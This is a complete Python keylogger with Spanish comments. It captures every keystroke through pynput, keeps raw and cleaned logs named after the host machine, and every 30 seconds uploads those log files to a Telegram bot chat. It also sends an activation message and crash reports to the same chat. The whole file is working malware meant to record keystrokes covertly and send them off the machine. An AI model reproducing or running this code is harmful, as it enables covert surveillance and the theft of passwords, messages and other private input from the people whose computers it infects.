from dotenv import load_dotenv
import os
import time
import threading
import socket
import requests
import traceback
from pynput import keyboard
from pynput.keyboard import Key, Listener

load_dotenv()

BOT_TOKEN = os.getenv("BOT_TOKEN")
CHAT_ID = os.getenv("CHAT_ID")
REPORT_INTERVAL_SECONDS = 30
MACHINE_ID = socket.gethostname()

RAW_LOG_FILE = f"raw_log_{MACHINE_ID}.txt"
CLEAN_LOG_FILE = f"clean_log_{MACHINE_ID}.txt"


raw_buffer = []
clean_buffer = []

shift_pressed = False
caps_lock_on = False

def on_press(key):
    """Callback para cada tecla presionada"""
    global shift_pressed, caps_lock_on
    

    try:
      
        raw_buffer.append(key.char)
    except AttributeError:
     
        raw_buffer.append(str(key))
    

    if key == Key.shift:
        shift_pressed = True
    elif key == Key.caps_lock:
        caps_lock_on = not caps_lock_on
    elif key == Key.backspace:
        if clean_buffer:
            clean_buffer.pop()
    elif key == Key.enter:
        clean_buffer.append('\n')
    elif key == Key.space:
        clean_buffer.append(' ')
    elif key == Key.tab:
        clean_buffer.append('\t')
    else:
        try:
           
            char = key.char
            if shift_pressed or caps_lock_on:
                char = char.upper()
            clean_buffer.append(char)
        except AttributeError:
         
            pass

def on_release(key):
    """Callback cuando se suelta una tecla"""
    global shift_pressed
    if key == Key.shift:
        shift_pressed = False

def write_buffers_to_files():
    """Escribe los buffers a los archivos de log"""
    
    with open(RAW_LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(''.join(raw_buffer))
    

    with open(CLEAN_LOG_FILE, 'a', encoding='utf-8') as f:
        f.write(''.join(clean_buffer))
    

    raw_buffer.clear()
    clean_buffer.clear()

def send_telegram_file(file_path):
    """Envía un archivo a través de la API de Telegram"""
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
        
        with open(file_path, 'rb') as f:
            files = {'document': f}
            data = {'chat_id': CHAT_ID}
            
            response = requests.post(url, files=files, data=data)
            
        if response.status_code == 200:
            return True
        else:

            return False
    except Exception:

        return False

def send_telegram_message(message):
    """Envía un mensaje de texto a través de la API de Telegram"""
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
        
        data = {
            'chat_id': CHAT_ID,
            'text': message
        }
        
        response = requests.post(url, data=data)
        
        if response.status_code == 200:
            return True
        else:

            return False
    except Exception:
 
        return False

def reporting_thread():
    """Hilo que maneja el envío periódico de logs"""

    send_telegram_message(f"🔴 Keylogger activado en máquina: {MACHINE_ID}")
    
    while True:
        time.sleep(REPORT_INTERVAL_SECONDS)

        write_buffers_to_files()
        
        if os.path.exists(RAW_LOG_FILE):
            send_telegram_file(RAW_LOG_FILE)
        
        if os.path.exists(CLEAN_LOG_FILE):
            send_telegram_file(CLEAN_LOG_FILE)

def main():
    """Función principal del keylogger"""
    try:
        report_thread = threading.Thread(target=reporting_thread)
        report_thread.daemon = True
        report_thread.start()
        
        with Listener(on_press=on_press, on_release=on_release) as listener:
            listener.join()
            
    except Exception as e:

        error_message = f"❌ ERROR CRÍTICO en {MACHINE_ID}:\n{str(e)}\n\n{traceback.format_exc()}"
        send_telegram_message(error_message)

if __name__ == "__main__":
    main()